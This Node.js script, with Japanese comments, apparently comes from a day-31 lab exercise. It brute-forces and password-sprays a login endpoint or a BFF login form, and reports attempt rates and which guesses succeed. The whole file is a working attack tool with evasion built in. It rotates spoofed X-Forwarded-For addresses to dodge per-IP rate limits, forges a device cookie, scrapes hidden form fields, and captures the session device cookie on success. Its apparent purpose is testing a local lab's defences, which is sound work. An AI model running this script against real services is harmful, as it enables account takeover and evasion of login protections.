// 総当たりのスクリプト（day31）。候補のパスワードを順に POST /tokens に送り、1秒あたりの試行・応答の内訳・当たるまでの時間を出す。
// 使い方: node brute.mjs --name alice --words words.txt [--url http://127.0.0.1:8101] [--c 8] [--secs 30] [--via bff]
//   --c       同時に送る数
//   --secs    この秒数で打ち切る
//   --names   名前を , で並べると、名前を順に替えながら試す（パスワード1つを多くの名前に試す「パスワードスプレー」）
//   --xff     X-Forwarded-For に入れる値。"rotate" なら毎回違う IP を名乗る（手順2で、名乗った IP を信じる危うさを見る）
//   --cookie  BFF に送る Cookie（端末の印 device=… を持ったブラウザのふりをする）
//   --via bff ブラウザと同じく BFF のログインの画面（Server Action のフォーム）に送る。--url は http://127.0.0.1:8100
import { readFileSync } from "node:fs";
import { parseArgs } from "node:util";

const { values: a } = parseArgs({
  options: {
    url: { type: "string", default: "http://127.0.0.1:8101" },
    name: { type: "string", default: "alice" },
    names: { type: "string" },
    words: { type: "string", default: new URL("words.txt", import.meta.url).pathname },
    c: { type: "string", default: "8" },
    secs: { type: "string", default: "30" },
    xff: { type: "string" },
    via: { type: "string", default: "go" },
    cookie: { type: "string" },
  },
});

// BFF の時は、ログインの画面の隠しの項目（どの Server Action を呼ぶか）を1回読む。JavaScript なしでも送れるフォームの形
let hidden = [];
if (a.via === "bff") {
  const html = await (await fetch(`${a.url}/login`)).text();
  const form = html.match(/<form[^>]*>(.*?)<\/form>/s)[1];
  hidden = [...form.matchAll(/<input type="hidden" name="([^"]+)"(?: value="([^"]*)")?/g)].map((m) => [m[1], (m[2] ?? "").replaceAll("&quot;", '"')]);
}

const words = readFileSync(a.words, "utf8").split("\n").filter(Boolean);
const names = a.names ? a.names.split(",") : [a.name];
const jobs = words.flatMap((pw) => names.map((name) => ({ name, pw })));
const deadline = Date.now() + Number(a.secs) * 1000;
const t0 = Date.now();
const status = {};
let next = 0;
let tried = 0;
const found = [];

async function worker() {
  while (Date.now() < deadline) {
    const job = jobs[next++];
    if (!job) return;
    const headers = { "content-type": "application/json" };
    if (a.xff === "rotate") headers["x-forwarded-for"] = `198.51.100.${tried % 250}`;
    else if (a.xff) headers["x-forwarded-for"] = a.xff;
    let outcome;
    if (a.via === "bff") {
      // 成功は 303 でトップへ。失敗は 200 で、画面に言葉が出る
      const body = new FormData();
      for (const [k, v] of hidden) body.append(k, v);
      body.append("name", job.name);
      body.append("password", job.pw);
      delete headers["content-type"];
      if (a.cookie) headers.cookie = a.cookie;
      const r = await fetch(`${a.url}/login`, { method: "POST", headers, body, redirect: "manual" });
      const text = await r.text();
      outcome = r.status === 303 ? "ok" : text.includes("多すぎ") ? "limited" : text.includes("違うか") ? "wrong" : `other${r.status}`;
      if (outcome === "ok") job.device = r.headers.getSetCookie().find((c) => c.startsWith("device="))?.split(";")[0];
    } else {
      const r = await fetch(`${a.url}/tokens`, { method: "POST", headers, body: JSON.stringify({ name: job.name, password: job.pw }) });
      await r.arrayBuffer();
      outcome = { 200: "ok", 401: "wrong", 429: "limited" }[r.status] ?? `other${r.status}`;
    }
    tried++;
    status[outcome] = (status[outcome] ?? 0) + 1;
    if (outcome === "ok") {
      found.push({ ...job, after: tried, secs: (Date.now() - t0) / 1000 });
      if (found.length === names.length) return;
    }
  }
}

await Promise.all(Array.from({ length: Number(a.c) }, worker));
const secs = (Date.now() - t0) / 1000;
console.log(JSON.stringify({ tried, secs: +secs.toFixed(1), perSec: +(tried / secs).toFixed(1), status, found }, null, 1));
